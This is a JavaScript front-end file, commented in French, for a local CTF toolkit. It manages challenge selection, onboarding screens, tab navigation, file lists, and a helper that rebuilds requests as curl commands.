// État global : CTF / catégorie / challenge sélectionnés.
const state = {
  ctf: "", cat: "", chall: "",
  detail: null,
  pwnWs: null,
  pwnLastRecv: "",
};

const $ = (sel) => document.querySelector(sel);
const $$ = (sel) => Array.from(document.querySelectorAll(sel));

// Échappe tout texte qui vient de la cible attaquée (titre de page, en-têtes,
// noms de champ/paramètre, liens...) avant de l'insérer en innerHTML -- ce
// contenu n'est PAS fiable : on analyse des sites potentiellement
// adversariaux (parfois des challenges XSS eux-mêmes), donc l'insérer tel
// quel ouvrirait une DOM-XSS dans l'outil lui-même.
// Icône du sprite Lucide déclaré en tête d'index.html (décorative : le
// texte à côté porte le sens).
function ic(name, cls = "") {
  return `<svg class="ic${cls ? " " + cls : ""}" aria-hidden="true"><use href="#i-${name}"></use></svg>`;
}
function escapeHtml(s) {
  return String(s ?? "").replace(/[&<>"']/g, c => ({ "&": "&amp;", "<": "&lt;", ">": "&gt;", '"': "&quot;", "'": "&#39;" }[c]));
}

// ── Défilement « collé en bas » des terminaux ───────────────────────────
// Un terminal suit le flux en direct tant que l'utilisateur est en bas ; s'il
// remonte pour lire, on le laisse, et on recolle dès qu'il revient près du bas.
function termAutoScroll(el) {
  if (!el || el._autoScroll) return el;
  el._autoScroll = true;
  el._stick = true;
  el.addEventListener("scroll", () => {
    el._stick = (el.scrollHeight - el.scrollTop - el.clientHeight) <= 32;
  }, { passive: true });
  return el;
}
function termFollow(el) {
  if (!el || el._stick === false) return;
  el.scrollTop = el.scrollHeight;
  // deuxième passe après reflow : les gros morceaux changent la hauteur
  requestAnimationFrame(() => { if (el._stick !== false) el.scrollTop = el.scrollHeight; });
}

function fileUrl(subdir, relpath) {
  if (!state.ctf || !state.cat || !state.chall) return "#";
  return `/api/ctfs/${enc(state.ctf)}/${enc(state.cat)}/${enc(state.chall)}/file/${subdir}/${relpath}`;
}
function enc(s) { return encodeURIComponent(s); }

// Reproduit une requête en commande curl prête à coller dans un terminal --
// utile pour rejouer/affiner une requête hors de l'outil (proxy, script,
// partage avec quelqu'un d'autre). Quoting shell simple mais correct : tout
// passe en quotes simples, les quotes simples internes s'échappent par
// '\'' (fermer, échapper une quote littérale, rouvrir).
function shQuote(s) {
  return "'" + String(s).replace(/'/g, "'\\''") + "'";
}
function buildCurlCommand({ url, method = "GET", data, cookie, headers }) {
  const parts = ["curl", "-s"];
  const m = (method || "GET").toUpperCase();
  if (m !== "GET") parts.push("-X", m);
  if (cookie) parts.push("-b", shQuote(cookie));
  if (headers) for (const [k, v] of Object.entries(headers)) parts.push("-H", shQuote(`${k}: ${v}`));
  if (data) parts.push("--data", shQuote(data));
  parts.push(shQuote(url));
  return parts.join(" ");
}
async function copyToClipboard(text, btn) {
  try {
    await navigator.clipboard.writeText(text);
  } catch (e) {
    // contexte non sécurisé ou permission refusée -- repli par sélection manuelle
    const ta = document.createElement("textarea");
    ta.value = text; ta.style.position = "fixed"; ta.style.opacity = "0";
    document.body.appendChild(ta); ta.select();
    try { document.execCommand("copy"); } catch (e2) { alert("Copie impossible, voici la commande :\n\n" + text); }
    document.body.removeChild(ta);
  }
  if (btn) {
    const original = btn.textContent;
    btn.textContent = "Copié !";
    setTimeout(() => { btn.textContent = original; }, 1500);
  }
}

// Affiche un résultat d'API de façon lisible (clé: valeur, blocs de texte
// multi-lignes séparés, listes à puces) au lieu d'un dump JSON brut.
function formatResult(r) {
  if (r == null) return "(vide)";
  if (typeof r === "string") return r;
  const lines = [];
  for (const [k, v] of Object.entries(r)) {
    if (v === null || v === undefined || v === "") continue;
    if (typeof v === "string") {
      lines.push(v.includes("\n") ? `── ${k} ──\n${v}` : `${k} : ${v}`);
    } else if (typeof v === "boolean" || typeof v === "number") {
      lines.push(`${k} : ${v}`);
    } else if (Array.isArray(v)) {
      if (!v.length) lines.push(`${k} : (aucun)`);
      else if (v.every(x => typeof x !== "object")) lines.push(`${k} :\n  - ` + v.join("\n  - "));
      else lines.push(`${k} :\n` + v.map(renderObjectCompact).join("\n"));
    } else if (isPlainObjectOfObjects(v)) {
      // dict de sous-résultats (ex: un essai de décodage par méthode) :
      // un bloc par entrée, plutôt qu'un dump JSON imbriqué illisible.
      const sub = Object.entries(v).map(([sk, sv]) => {
        const inner = Object.entries(sv)
          .filter(([, x]) => x !== null && x !== undefined && x !== "" && !(Array.isArray(x) && !x.length))
          .map(([sk2, sv2]) => Array.isArray(sv2) ? `  ${sk2} : ${sv2.join(", ")}` : `  ${sk2} : ${sv2}`)
          .join("\n");
        return `  [${sk}]\n${inner}`;
      }).join("\n\n");
      lines.push(`${k} :\n${sub || "  (aucun)"}`);
    } else {
      lines.push(`${k} :\n` + JSON.stringify(v, null, 2).split("\n").map(l => "  " + l).join("\n"));
    }
  }
  return lines.join("\n\n") || "(vide, rien à signaler)";
}
// Rend un objet simple sur une ligne compacte "clé=valeur, clé=valeur"
// pour les listes de résultats (ex: XOR bruteforce top 5) -- plus lisible
// qu'un JSON.stringify brut, sans prendre trop de place par entrée.
function renderObjectCompact(obj) {
  if (typeof obj !== "object" || obj === null) return "  " + String(obj);
  const parts = Object.entries(obj)
    .filter(([, x]) => x !== null && x !== undefined && x !== "" && !(Array.isArray(x) && !x.length))
    .map(([k, x]) => `${k}=${Array.isArray(x) ? x.join(",") : (typeof x === "object" ? JSON.stringify(x) : x)}`);
  return "  " + parts.join("  ·  ");
}
function isPlainObjectOfObjects(v) {
  if (typeof v !== "object" || v === null || Array.isArray(v)) return false;
  const vals = Object.values(v);
  return vals.length > 0 && vals.every(x => typeof x === "object" && x !== null && !Array.isArray(x));
}

// ── Tabs ─────────────────────────────────────────────────────────────
$$(".tab").forEach(btn => btn.addEventListener("click", () => {
  $$(".tab").forEach(b => b.classList.remove("active"));
  $$(".view").forEach(v => v.classList.remove("active"));
  btn.classList.add("active");
  $(`#view-${btn.dataset.tab}`).classList.add("active");
  onTabShown(btn.dataset.tab);
}));

// Initialisations paresseuses déclenchées à la première ouverture d'un onglet.
function onTabShown(tab) {
  if (tab === "cracking" && typeof hcInit === "function") hcInit();
}

// ── Challenge actif (badge du bandeau) ──────────────────────────────
// Un seul challenge actif à la fois, choisi depuis l'écran de démarrage
// (« Changer »). Les onglets sont de simples boîtes à outils : passer de
// Stegano à Crypto ne quitte JAMAIS le challenge -- l'ancienne cascade de
// menus CTF / catégorie / challenge le réinitialisait dès qu'on touchait
// à la catégorie, ce qui faisait « sortir » du challenge sans le vouloir.
async function setActiveChallenge(ctf, cat, chall) {
  state.ctf = ctf; state.cat = cat; state.chall = chall;
  if (ctf && cat && chall) await refreshChallenge();
  else { state.detail = null; renderChallenge(null); }
}
function renderActiveBadge() {
  const has = state.ctf && state.cat && state.chall;
  $("#active-chall").classList.toggle("is-empty", !has);
  $("#ac-name").textContent = has ? state.chall : "aucun -- choisis-en un";
  $("#ac-path").textContent = has ? `${state.ctf} / ${state.cat}` : "";
  const solved = has && state.detail && state.detail.flag;
  $("#ac-dot").className = "ac-dot" + (has ? (solved ? " solved" : " on") : "");
  $("#ac-dot").title = solved ? `flag trouvé : ${state.detail.flag}` : "";
  // repère l'onglet qui correspond à la catégorie du challenge actif
  const home = TAB_BY_CATEGORY[(state.cat || "").toLowerCase()];
  $$(".tab").forEach(t => t.classList.toggle("is-home", !!home && t.dataset.tab === home));
  $("#btn-change-chall").textContent = has ? "Changer" : "Ouvrir un challenge";
  updateSaveChallBtn();
}
$("#btn-change-chall").addEventListener("click", startOnboarding);

// ── Enregistrer le challenge depuis l'onglet ouvert ───────────────────
// Sans challenge, tous les onglets restent utilisables. Le bouton propose
// d'en créer un dans la catégorie de l'onglet affiché ; ce qui a été fait
// avant (Prog, Page web : gardés sous une clé « brouillon ») le suit.
const CAT_BY_TAB = { appscript: "appscript", appsysteme: "appsysteme", cracking: "cracking", crypto: "crypto",
  forensics: "forensics", pwn: "pwn", network: "reseau", stego: "stego", web: "web", rev: "rev", osint: "osint" };
function currentTabCategory() {
  return CAT_BY_TAB[$(".tab.active")?.dataset.tab] || "";
}
function updateSaveChallBtn() {
  const btn = $("#btn-save-chall");
  if (!btn) return;
  const cat = currentTabCategory();
  const has = state.ctf && state.cat && state.chall;
  const sameCat = has && TAB_BY_CATEGORY[(state.cat || "").toLowerCase()] === $(".tab.active")?.dataset.tab;
  // visible dans une catégorie, sauf si le challenge actif est déjà de celle-ci
  btn.style.display = cat && !sameCat ? "" : "none";
  btn.textContent = has ? "Enregistrer un nouveau challenge ici" : "Enregistrer le challenge";
}
$(".tabs").addEventListener("click", (e) => { if (e.target.closest(".tab")) updateSaveChallBtn(); });

async function openSaveChall() {
  const pop = $("#save-chall-pop");
  const cat = currentTabCategory() || lastCategory() || "misc";
  $("#scp-cat").innerHTML = OB_CATEGORIES.map(c =>
    `<option value="${c.key}"${c.key === cat ? " selected" : ""}>${escapeHtml(c.label)}</option>`).join("");
  $("#scp-name").value = autoChallName(cat);
  pop.hidden = false;
  let ctfs = [], last = "";
  try { ctfs = await API.get("/api/ctfs"); } catch (e) { /* liste vide */ }
  try { last = (await API.get("/api/ctfs/suggestions")).last_ctf || ""; } catch (e) { /* rien */ }
  $("#scp-ctf-list").innerHTML = ctfs.map(c => `<option value="${escapeHtml(c)}">`).join("");
  if (!$("#scp-ctf").value) $("#scp-ctf").value = last || ctfs[0] || "";
  scpFillFlagFormat();
  ($("#scp-ctf").value ? $("#scp-name") : $("#scp-ctf")).focus();
  $("#scp-name").select();
}
// pré-remplit le format : celui du CTF tapé, sinon celui utilisé sans challenge
async function scpFillFlagFormat() {
  const ctf = $("#scp-ctf").value.trim();
  $("#scp-flagfmt").value = (ctf && await getFlagFormat(ctf)) || await getFlagFormat("");
}
$("#scp-ctf").addEventListener("change", scpFillFlagFormat);
function closeSaveChall() { $("#save-chall-pop").hidden = true; }
$("#btn-save-chall").addEventListener("click", () => $("#save-chall-pop").hidden ? openSaveChall() : closeSaveChall());
$("#scp-cancel").addEventListener("click", closeSaveChall);
$("#scp-cat").addEventListener("change", () => { $("#scp-name").value = autoChallName($("#scp-cat").value); });
$("#save-chall-pop").addEventListener("keydown", (e) => { if (e.key === "Escape") closeSaveChall(); });
document.addEventListener("pointerdown", (e) => {
  const pop = $("#save-chall-pop");
  if (!pop.hidden && !e.target.closest("#save-chall-pop, #btn-save-chall")) closeSaveChall();
});
$("#save-chall-pop").addEventListener("submit", async (e) => {
  e.preventDefault();
  const ctf = $("#scp-ctf").value.trim();
  const cat = $("#scp-cat").value;
  const chall = $("#scp-name").value.trim() || autoChallName(cat);
  if (!ctf) { $("#scp-ctf").focus(); showToast("Donne un nom de CTF.", 3000, "fail"); return; }
  // range le travail en cours sous la clé courante avant de changer de challenge
  const wasDraft = !(state.ctf && state.cat && state.chall);
  if (typeof pwnSave === "function") pwnSave();
  if (typeof wpSave === "function") wpSave();
  try {
    await API.postForm(`/api/ctfs/${enc(ctf)}/${enc(cat)}/${enc(chall)}`, new FormData());
  } catch (err) { showToast("Enregistrement impossible : " + escapeHtml(err.message), 6000, "fail"); return; }
  if (wasDraft) {
    for (const base of ["ctftk-pwn", "ctftk-webprog"]) {
      try {
        const draft = localStorage.getItem(`${base}:_`);
        const key = `${base}:${ctf}/${cat}/${chall}`;
        if (draft && !localStorage.getItem(key)) localStorage.setItem(key, draft);
        localStorage.removeItem(`${base}:_`);
      } catch (e2) { /* stockage plein ou privé */ }
    }
  }
  const fmt = $("#scp-flagfmt").value.trim();
  if (fmt && normalizeFlagFormat(fmt) !== await getFlagFormat(ctf)) {
    try { await saveFlagFormat(ctf, fmt); } catch (e3) { showToast("Format de flag refusé : " + escapeHtml(e3.message), 5000, "fail"); }
  }
  rememberCategory(cat);
  closeSaveChall();
  await setActiveChallenge(ctf, cat, chall);
  toastChallenge("Challenge enregistré :");
});

async function refreshChallenge() {
  const detail = await API.get(`/api/ctfs/${enc(state.ctf)}/${enc(state.cat)}/${enc(state.chall)}`);
  state.detail = detail;
  renderChallenge(detail);
  // pour que `ctfw` dans le terminal suive le challenge affiché ici
  API.post("/api/ctfs/current", { ctf: state.ctf, cat: state.cat, chall: state.chall }).catch(() => {});
}

function renderChallenge(detail) {
  const summary = $("#challenge-summary");
  const flagBox = $("#flag-box");
  renderActiveBadge();
  if (typeof pwnLoad === "function") pwnLoad();
  if (typeof wpLoad === "function") wpLoad();
  $("#dash-handoff").style.display = detail ? "" : "none";
  if (!detail) {
    summary.textContent = "Aucun challenge : tous les onglets sont utilisables. « Enregistrer le challenge » (en haut, dans une catégorie) en crée un pour garder fichiers, notes et flag.";
    flagBox.style.display = "none";
    $("#notes-editor").value = "";
    $("#journal-output").textContent = "";
    renderFileList("#list-files", []);
    renderFileList("#list-scans", []);
    renderFileList("#list-loot", []);
    fillFileSelect("#stego-file", []);
    updateStegoTiles();
    fillFileSelect("#poly-carrier", []);
    fillFileSelect("#poly-payload", []);
    fillFileSelect("#forensics-file", []);
    fillFileSelect("#network-file", []);
    fillFileSelect("#crack-zip-file", []);
    fillWordlistSelect([]);
    fillFileSelect("#rev-file", []);
    fillFileSelect("#osint-file", []);
    $("#diff-a").innerHTML = ""; $("#diff-b").innerHTML = "";
    return;
  }
  summary.innerHTML = `<b>${detail.ctf}</b> / ${detail.category} / ${detail.challenge}<br>
    <span class="muted">${detail.dir}</span>`;
  flagBox.style.display = "";
  renderFlagFormatInfo();
  $("#notes-editor").value = detail.notes || "";
  $("#journal-output").textContent = detail.journal || "(vide pour l'instant)";
  renderFileList("#list-files", detail.files, "files");
  renderFileList("#list-scans", detail.scans, "scans");
  renderFileList("#list-loot", detail.loot, "loot");
  fillFileSelect("#stego-file", detail.files);
  updateStegoTiles();
  fillFileSelect("#poly-carrier", detail.files);
  fillFileSelect("#poly-payload", detail.files);
  fillFileSelect("#forensics-file", detail.files);
  fillFileSelect("#network-file", detail.files);
  fillFileSelect("#crack-zip-file", detail.files);
  fillWordlistSelect(detail.files);
  fillFileSelect("#rev-file", detail.files);
  fillFileSelect("#osint-file", detail.files);
  fillDiffSelects();
  if (detail.files.length) setColorPreviewSrc(detail.files[0].path);
}

function renderFileList(sel, files, subdir) {
  const el = $(sel);
  if (!files || !files.length) { el.innerHTML = `<li class="muted">(vide)</li>`; return; }
  el.innerHTML = files.map(f => `<li><a href="${fileUrl(subdir, f.path)}" target="_blank">${f.path}</a><span class="muted">${f.size}o</span></li>`).join("");
}
function fillFileSelect(sel, files) {
  const el = $(sel);
  if (!files || !files.length) { el.innerHTML = `<option value="">(aucun fichier)</option>`; return; }
  el.innerHTML = files.map(f => `<option value="${f.path}">${f.path}</option>`).join("");
}
// La wordlist du cracking ZIP garde l'option « liste intégrée seule » en tête.
function fillWordlistSelect(files) {
  const el = $("#crack-zip-wl");
  if (!el) return;
  const opts = [`<option value="">liste intégrée seule</option>`]
    .concat((files || []).map(f => `<option value="${f.path}">${f.path}</option>`));
  el.innerHTML = opts.join("");
}

// ── Terminal / éditeur ───────────────────────────────────────────────
// Boutons présents à plusieurs endroits (Dashboard, Pwn, Reverse) : toujours
// sur le challenge ACTIF du bandeau, jamais sur autre chose.
$$(".btn-open-terminal").forEach(b => b.addEventListener("click", async () => {
  if (!requireChallenge()) return;
  const r = await API.post(`/api/ctfs/${enc(state.ctf)}/${enc(state.cat)}/${enc(state.chall)}/open-terminal`);
  if (!r.ok) throw new Error("Impossible d'ouvrir le terminal (aucun terminal détecté ?)");
  showToast(`Terminal ouvert dans <b>${escapeHtml(state.chall)}</b>`, 2500, "ok");
}));
// solve.py : ouvre le DOSSIER du challenge dans l'IDE (curseur sur
// solve.py), crée le script s'il manque et y met la cible connue (hôte et
// port de l'onglet Pwn/Prog) tant que ses marqueurs sont vierges.
async function openInIde(path = "solve.py") {
  if (!requireChallenge()) return;
  const params = { path };
  const host = $("#pwn-host")?.value.trim(), port = parseInt($("#pwn-port")?.value, 10);
  if (host && port) { params.host = host; params.port = port; }
  const r = await API.post(`/api/ctfs/${enc(state.ctf)}/${enc(state.cat)}/${enc(state.chall)}/open-editor`, null, params);
  const extra = [
    r.created ? "créé" : "",
    ...(r.filled || []),
    (r.prepared || []).length ? "interpréteur Python configuré" : "",
  ].filter(Boolean).map(escapeHtml).join(" · ");
  if (r.ok) {
    showToast(`<b>${escapeHtml(path)}</b> ouvert dans <b>${escapeHtml(r.editor)}</b>${r.line ? ` (ligne ${r.line})` : ""}` +
      (extra ? `<br><span class="muted">${extra}</span>` : "") +
      `<br><span class="muted">F5 dans VS Code : local / REMOTE / DEBUG déjà prêts</span>`, 5000, "ok");
  } else {
    showToast(`${escapeHtml(r.error || "Impossible d'ouvrir l'éditeur")}<br>` +
      `<code>${escapeHtml(r.run)}</code><br><span class="muted">chemin copié dans le presse-papiers</span>`, 12000, "fail");
    navigator.clipboard?.writeText(r.path).catch(() => {});
    throw new Error("éditeur introuvable");
  }
  if (r.created) refreshChallenge().catch(() => {});
}
$$(".btn-open-editor").forEach(b => b.addEventListener("click", () => openInIde("solve.py")));
function requireChallenge() {
  if (!state.ctf || !state.cat || !state.chall) {
    showToast("Il faut un challenge pour ça : clique <b>Enregistrer le challenge</b> en haut à droite.", 4500, "fail");
    return false;
  }
  return true;
}

// ── Écran de démarrage plein écran : catégorie -> fichier -> section ──
const wizard = { category: "", selectedDownloads: new Set(), challNameTouched: false };

// Un nom de challenge par défaut toujours valide : repris du fichier si on
// en a choisi un, sinon "<catégorie>-HHMM". Évite l'écran de nom bloquant
// quand on veut juste aller vite (Entrée enchaîne de bout en bout).
function autoChallName(cat) {
  const d = new Date();
  const hhmm = String(d.getHours()).padStart(2, "0") + String(d.getMinutes()).padStart(2, "0");
  return `${(cat || "chall").toLowerCase()}-${hhmm}`;
}
function lastCategory() {
  try { return localStorage.getItem("ctftk-last-cat") || ""; } catch (e) { return ""; }
}
function rememberCategory(cat) {
  try { localStorage.setItem("ctftk-last-cat", cat); } catch (e) { /* navigation privée */ }
}

function fmtSize(bytes) {
  if (bytes < 1024) return `${bytes} o`;
  if (bytes < 1024 * 1024) return `${(bytes / 1024).toFixed(1)} Ko`;
  return `${(bytes / 1024 / 1024).toFixed(1)} Mo`;
}
function fmtTime(mtime) {
  const d = new Date(mtime * 1000);
  const now = new Date();
  const sameDay = d.toDateString() === now.toDateString();
  return sameDay ? d.toLocaleTimeString([], { hour: "2-digit", minute: "2-digit" })
                 : d.toLocaleDateString();
}
function baseName(filename) {
  return filename.replace(/\.[^./]+$/, "").replace(/\(\d+\)$/, "");
}

const OB_CATEGORIES = [
  { key: "appscript", label: "App - Script", sub: "script vulnérable : injection de commande, reverse shell" },
  { key: "appsysteme", label: "App - Système", sub: "accès à une machine : élévation de privilèges" },
  { key: "cracking", label: "Cracking", sub: "casser un mot de passe : hash, archive ZIP" },
  { key: "stego", label: "Stéganographie", sub: "image, audio ou fichier qui cache quelque chose" },
  { key: "forensics", label: "Forensic", sub: "image disque, dump mémoire, carving" },
  { key: "reseau", label: "Réseau", sub: "capture pcap : flux TCP, identifiants, protocoles" },
  { key: "crypto", label: "Cryptanalyse", sub: "texte chiffré, hash, RSA, XOR" },
  { key: "web", label: "Web", sub: "site à attaquer : formulaires, paramètres, cookies" },
  { key: "pwn", label: "Programmation", sub: "le serveur pose des questions, on répond avec des blocs" },
  { key: "rev", label: "Reverse", sub: "binaire à comprendre et casser" },
  { key: "osint", label: "OSINT", sub: "retrouver une info à partir d'indices publics" },
  { key: "misc", label: "Autre", sub: "rien de tout ça, ou pas encore clair" },
];
const TAB_BY_CATEGORY = {
  appscript: "appscript", "app-script": "appscript", "app - script": "appscript",
  appsysteme: "appsysteme", "app-systeme": "appsysteme", "app - système": "appsysteme", "app-système": "appsysteme",
  cracking: "cracking",
  stego: "stego", stegano: "stego", "stéganographie": "stego", steganographie: "stego",
  forensics: "forensics", forensic: "forensics",
  reseau: "network", network: "network", "réseau": "network",
  crypto: "crypto", cryptanalyse: "crypto",
  web: "web",
  pwn: "pwn", prog: "pwn", programmation: "pwn",
  rev: "rev", reverse: "rev",
  osint: "osint",
};

function switchTab(tabName) {
  const btn = $(`.tab[data-tab="${tabName}"]`);
  if (!btn) return;
  $$(".tab").forEach(b => b.classList.remove("active"));
  $$(".view").forEach(v => v.classList.remove("active"));
  btn.classList.add("active");
  $(`#view-${tabName}`).classList.add("active");
  updateSaveChallBtn();
  onTabShown(tabName);
}

// ── Pile d'écrans plein écran (start -> catégorie -> fichier, ou reprise) ──
const ob = { stack: ["ob-start"] };
function obShow(id) {
  $$(".ob-screen").forEach(s => s.classList.remove("active"));
  $(`#${id}`).classList.add("active");
  $("#ob-back").style.display = (id === "ob-start") ? "none" : "block";
}
function obGo(id) { ob.stack.push(id); obShow(id); }
function obBack() {
  if (ob.stack.length > 1) ob.stack.pop();
  obShow(ob.stack[ob.stack.length - 1]);
}
$("#ob-back").addEventListener("click", obBack);

function startOnboarding() {
  ob.stack = ["ob-start"];
  document.body.classList.add("onboarding-active");
  obShow("ob-start");
  offerContinueTile(); // « Continuer X » = revenir au challenge actif sans rien changer
  offerQuickCreateTile(); // « Création rapide » = nouveau challenge vide dans le dernier CTF/catégorie
}

// Raccourci : crée un challenge vide dans le dernier CTF + la dernière
// catégorie, nom auto, et file droit dans l'outil. Apparaît seulement si on
// a déjà un CTF et une catégorie connus. Pour aller vite sans rien ressaisir.
async function offerQuickCreateTile() {
  $("#ob-btn-quick")?.remove();
  let sugg;
  try { sugg = await API.get("/api/ctfs/suggestions"); } catch (e) { return; }
  const ctf = (sugg && sugg.last_ctf) || "";
  const cat = lastCategory() || (sugg && sugg.categories && sugg.categories[0]) || "";
  if (!ctf || !cat) return;
  const catLabel = (OB_CATEGORIES.find(c => c.key === cat) || {}).label || cat;
  const html = `
    <button type="button" class="tile big ob-quick" id="ob-btn-quick">
      <span class="tile-title">${ic("zap")} Création rapide</span>
      <span class="tile-sub">${escapeHtml(ctf)} / ${escapeHtml(catLabel)} -- challenge vide, direct dans l'outil</span>
    </button>`;
  const cont = $("#ob-btn-continue");
  if (cont) cont.insertAdjacentHTML("afterend", html);
  else $("#ob-start-tiles").insertAdjacentHTML("afterbegin", html);
  $("#ob-btn-quick").addEventListener("click", async () => {
    const chall = autoChallName(cat);
    try {
      await API.postForm(`/api/ctfs/${enc(ctf)}/${enc(cat)}/${enc(chall)}`, new FormData());
      await setActiveChallenge(ctf, cat, chall);
      endOnboarding(cat);
      toastChallenge("Challenge créé :");
    } catch (err) { alert("Création rapide impossible : " + err.message); }
  });
}
function endOnboarding(category) {
  document.body.classList.remove("onboarding-active");
  if (category) switchTab(TAB_BY_CATEGORY[category.toLowerCase()] || "dashboard");
  else updateSaveChallBtn(); // entrée libre : on reste sur l'onglet ouvert
}
$("#btn-reopen-onboarding").addEventListener("click", startOnboarding);
$("#ob-btn-free").addEventListener("click", () => endOnboarding(""));
document.addEventListener("keydown", (e) => {
  if (e.key !== "Escape" || !document.body.classList.contains("onboarding-active")) return;
  if (ob.stack.length > 1) obBack(); else endOnboarding("");
});

async function offerContinueTile() {
  const grid = $("#ob-start-tiles");
  $("#ob-btn-continue")?.remove();
  try {
    const cur = await API.get("/api/ctfs/current");
    if (!(cur && cur.ctf && cur.cat && cur.chall)) return;
    grid.insertAdjacentHTML("afterbegin", `
      <button type="button" class="tile primary big" id="ob-btn-continue">
        <span class="tile-title">Continuer ${cur.chall}</span>
        <span class="tile-sub">${cur.ctf} / ${cur.cat} -- le dernier challenge ouvert</span>
      </button>`);
    $("#ob-btn-new").classList.remove("primary");
    $("#ob-btn-continue").addEventListener("click", async () => {
      await setActiveChallenge(cur.ctf, cur.cat, cur.chall);
      endOnboarding(cur.cat);
      toastChallenge("Challenge repris :");
    });
  } catch (e) { /* pas de challenge actif */ }
}

// Assistant "nouveau challenge" en 4 écrans bien séparés (CTF -> catégorie
// -> fichier -> nom), chacun sa propre page -- demandé explicitement, après
// une version précédente tout-sur-une-page jugée moins claire. Entrée
// valide chaque étape au clavier. Les CTF existants se choisissent en
// tuiles cliquables (pas de ressaisie), avec une tuile "+" à part pour en
// démarrer un nouveau. Le nom du challenge est écrit dans son champ dès
// qu'un fichier est choisi (pas un défaut silencieux appliqué à la volée).
function showCtfNewRow(focus) {
  $$("#ob-ctf-tiles .tile").forEach(x => x.classList.remove("selected"));
  $("#ob-ctf-new-row").style.display = "";
  if (focus) { $("#ob-new-ctf").value = ""; $("#ob-new-ctf").focus(); }
}

async function pickObCategory(key) {
  wizard.category = key;
  rememberCategory(key);
  await loadObDownloads();
  obGo("ob-new-file");
}
// Sur l'écran catégorie, Entrée reprend la dernière catégorie (présélectionnée).
$("#ob-new-category").addEventListener("keydown", (e) => {
  if (e.key !== "Enter") return;
  const sel = $("#ob-category-tiles .ob-pick-category.selected");
  if (sel) { e.preventDefault(); pickObCategory(sel.dataset.key); }
});

$("#ob-btn-new").addEventListener("click", async () => {
  wizard.category = "";
  wizard.challNameTouched = false;
  $("#ob-new-ctf").value = "";
  $("#ob-new-ctf-flagfmt").value = "";
  $("#ob-new-chall").value = "";
  $("#ob-chall-name-hint").textContent = "";
  $("#ob-ctf-new-row").style.display = "none";
  const lastCat = lastCategory();
  $("#ob-category-tiles").innerHTML = OB_CATEGORIES.map(c => `
    <button type="button" class="tile big ob-pick-category${c.key === lastCat ? " selected" : ""}" data-key="${c.key}">
      <span class="tile-title">${c.label}${c.key === lastCat ? ' <span class="ob-chip">dernière</span>' : ""}</span>
      <span class="tile-sub">${c.sub}</span>
    </button>`).join("");
  $$(".ob-pick-category").forEach(b => b.addEventListener("click", () => pickObCategory(b.dataset.key)));

  let ctfs = [];
  try { ctfs = await API.get("/api/ctfs"); } catch (e) { /* liste vide, tant pis */ }
  $("#ob-ctf-tiles").innerHTML = ctfs.map(c => `
      <button type="button" class="tile big ob-pick-ctf" data-v="${escapeHtml(c)}"><span class="tile-title">${escapeHtml(c)}</span></button>`
    ).join("") + `<button type="button" class="tile big tile-add" id="ob-btn-ctf-add"><span class="tile-title">+ Nouveau CTF</span></button>`;
  $$(".ob-pick-ctf").forEach(b => b.addEventListener("click", () => {
    $("#ob-new-ctf").value = b.dataset.v;
    $("#ob-new-ctf-flagfmt").value = "";   // CTF existant : on garde son format
    obCtfNext();
  }));
  $("#ob-btn-ctf-add").addEventListener("click", () => showCtfNewRow(true));
  if (!ctfs.length) showCtfNewRow(false);

  try {
    const sugg = await API.get("/api/ctfs/suggestions");
    $("#ob-new-ctf").value = sugg.last_ctf || "";
  } catch (e) { /* champ vide, tant pis */ }
  obGo("ob-screen-ctf");
});

function obCtfNext() {
  if (!$("#ob-new-ctf").value.trim()) { alert("Donne un nom de CTF."); return; }
  const fmtIn = $("#ob-new-ctf-flagfmt");
  if (fmtIn.value.trim() && !/^[A-Za-z0-9_.\-]*(\{.*\}?)?$/.test(fmtIn.value.trim())) {
    showToast("Format de flag invalide : attendu un préfixe puis {}, ex. RM{}", 4000, "fail"); fmtIn.focus(); return;
  }
  obGo("ob-new-category");
}
$("#ob-btn-ctf-next").addEventListener("click", obCtfNext);
$("#ob-new-ctf").addEventListener("keydown", (e) => { if (e.key === "Enter") { e.preventDefault(); obCtfNext(); } });
$("#ob-new-ctf-flagfmt").addEventListener("keydown", (e) => { if (e.key === "Enter") { e.preventDefault(); obCtfNext(); } });

// Dès qu'un nom est choisi, il est écrit en clair dans le champ -- sauf si
// l'utilisateur a déjà tapé le sien à la main, pour ne pas lui écraser.
function updateDefaultChallName() {
  if (wizard.challNameTouched) return;
  const manualFiles = $("#ob-new-files").files;
  const picked = wizard.selectedDownloads.size ? Array.from(wizard.selectedDownloads)[0]
    : (manualFiles.length ? manualFiles[0].name : "");
  $("#ob-new-chall").value = picked ? baseName(picked) : autoChallName(wizard.category);
  $("#ob-chall-name-hint").textContent = picked ? `repris du fichier "${picked}" -- modifiable` : "nom par défaut -- modifiable, ou Entrée";
}
$("#ob-new-chall").addEventListener("input", () => { wizard.challNameTouched = true; });
$("#ob-new-chall").addEventListener("keydown", (e) => { if (e.key === "Enter") { e.preventDefault(); $("#ob-btn-create").click(); } });

function renderObDownloadsList(dir, files) {
  $("#ob-downloads-dir-label").textContent = `Récents dans ${dir}`;
  const el = $("#ob-downloads-list");
  if (!files.length) { el.innerHTML = `<li class="muted">(aucun fichier trouvé)</li>`; return; }
  el.innerHTML = files.map(f => `
    <li class="downloads-item">
      <label>
        <input type="checkbox" value="${f.name}">
        <span class="downloads-name">${f.name}</span>
        <span class="muted downloads-meta">${fmtSize(f.size)} · ${fmtTime(f.mtime)}</span>
      </label>
    </li>`).join("");
  el.querySelectorAll('input[type=checkbox]').forEach(cb => cb.addEventListener("change", () => {
    if (cb.checked) wizard.selectedDownloads.add(cb.value);
    else wizard.selectedDownloads.delete(cb.value);
  }));
}
async function loadObDownloads() {
  wizard.selectedDownloads.clear();
  $("#ob-new-files").value = "";
  if (typeof obRenderDropFiles === "function") obRenderDropFiles();
  const downloads = await API.get("/api/ctfs/downloads/recent?limit=30");
  renderObDownloadsList(downloads.dir, downloads.files);
}
$("#ob-btn-refresh-downloads").addEventListener("click", loadObDownloads);

// Zone de glisser-déposer de l'écran de démarrage : montre les fichiers choisis
// et accepte le drop (en les plaçant dans l'input réel).
function obRenderDropFiles() {
  const input = $("#ob-new-files");
  const zone = $("#ob-dropzone");
  const box = $("#ob-dz-files");
  if (!input || !zone || !box) return;
  const files = [...input.files];
  if (!files.length) {
    zone.classList.remove("has-files");
    box.hidden = true; box.innerHTML = "";
  } else {
    box.innerHTML = files.map(f => `<span class="ob-dz-chip">${escapeHtml(f.name)}</span>`).join("");
    box.hidden = false; zone.classList.add("has-files");
  }
  updateDefaultChallName();
}
(function wireObDropzone() {
  const input = $("#ob-new-files");
  const zone = $("#ob-dropzone");
  if (!input || !zone) return;
